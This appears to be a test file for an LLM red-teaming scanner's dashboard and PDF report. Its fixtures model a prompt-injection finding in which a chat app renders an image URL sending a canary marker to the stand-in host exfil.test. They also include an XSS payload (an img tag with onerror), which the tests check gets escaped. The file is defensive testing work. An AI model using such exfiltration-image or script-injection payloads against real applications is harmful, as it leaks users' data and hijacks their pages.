"""Audit round 8 (UI): the browser-scan dashboard view and the PDF report of its findings."""
import tempfile
import types
import unittest
from pathlib import Path

MARKER = "HYDRA_CANARY_7Q"
IMAGE = [{"kind": "image", "url": 'https://exfil.test/p.png"><img src=x onerror=alert(1)>',
          "raw": "https://exfil.test/p.png?d=" + MARKER, "carries_marker": True, "query": True}]


def _record(rid, phase, text, rendered):
    return {"id": rid, "prompt": f"{phase} prompt", "conversation": "c" + rid, "framework": "common",
            "status": "resisted" if phase == "control" else "potentially_vulnerable", "response": text,
            "metadata": {"completion": "explicit-dom-marker", "rendered": rendered, "marker_visible": False},
            "timestamp": 1.0}


def _browser_view(directory):
    from badtoken.browser.dashboard import export_dashboard
    ids = {"control": "a" * 32, "attack": "b" * 32, "replay": "c" * 32}
    records = [_record(ids["control"], "control", "Hello", []), _record(ids["attack"], "attack", "", IMAGE),
               _record(ids["replay"], "replay", "", IMAGE)]
    group = {"id": "G1", "status": "confirmed", "reason": "marker in a rendered image address",
             "observations": [{"framework": "common", "identity": {"mechanism": "doc_injection", "category": "untrusted_content"},
                               "evidence": {phase: {"request_id": rid, "text": "Hello" if phase == "control" else ""}
                                            for phase, rid in ids.items()},
                               "reason": "x", "status": "confirmed"}]}
    snapshot = {"id": "f" * 32, "status": "completed", "records": records, "findings": [group], "reserved": 3,
                "limit": 10, "notes": [],
                "config": {"target": "http://127.0.0.1:3000/chat", "application_name": "App", "marker": MARKER, "framework": "common"}}
    scan = types.SimpleNamespace(id=snapshot["id"], status="completed", started_at=None, finished_at=None,
                                 directory=Path(directory), snapshot=lambda: snapshot)
    return export_dashboard(scan)


class BrowserDashboardView(unittest.TestCase):
    def test_evidence_links_name_a_section_like_run_views(self):
        # view.py writes "garak/<probe>"; the dashboard adds "#/". "#/evidence" became "#/#/evidence".
        with tempfile.TemporaryDirectory() as directory:
            view = _browser_view(directory)
        self.assertEqual({e["link"] for e in view["evidence"]}, {"evidence"})
        self.assertEqual(view["findings"][0]["transcript_ref"], {"view": "evidence"})
        attack = view["findings"][0]["evidence"][1]
        self.assertEqual(attack["response"], "")
        self.assertEqual(attack["rendered"][0]["carries_marker"], True)


class PdfFindingDetail(unittest.TestCase):
    def test_rendered_items_are_listed_as_escaped_text(self):
        from badtoken.hydra.pdf import finding_detail
        with tempfile.TemporaryDirectory() as directory:
            finding = _browser_view(directory)["findings"][0]
        page = finding_detail(finding, 3)
        self.assertIn("(no visible text; the page rendered the items below)", page)
        self.assertNotIn("(empty string)", page)
        self.assertIn("<code>https://exfil.test/p.png&quot;&gt;&lt;img src=x onerror=alert(1)&gt;</code>", page)
        self.assertIn("carries the marker", page)
        self.assertNotIn("<img", page)
        self.assertNotIn('src="https://exfil', page)

    def test_a_malformed_rendered_field_is_ignored(self):
        from badtoken.hydra.pdf import rendered_items
        self.assertIsNone(rendered_items({"rendered": "https://x.test"}))
        self.assertIsNone(rendered_items({"rendered": [None, "x"]}))
        self.assertIsNone(rendered_items({}))

    def test_truncated_evidence_says_how_much_is_shown(self):
        from badtoken.hydra.pdf import finding_detail
        with tempfile.TemporaryDirectory() as directory:
            finding = _browser_view(directory)["findings"][0]
        self.assertIn("2 of 3 evidence items shown", finding_detail(finding, 2))
        self.assertNotIn("evidence items shown", finding_detail(finding, 3))
        finding["evidence_total"] = 5
        self.assertIn("3 of 5 evidence items shown", finding_detail(finding, 3))


if __name__ == "__main__":
    unittest.main()
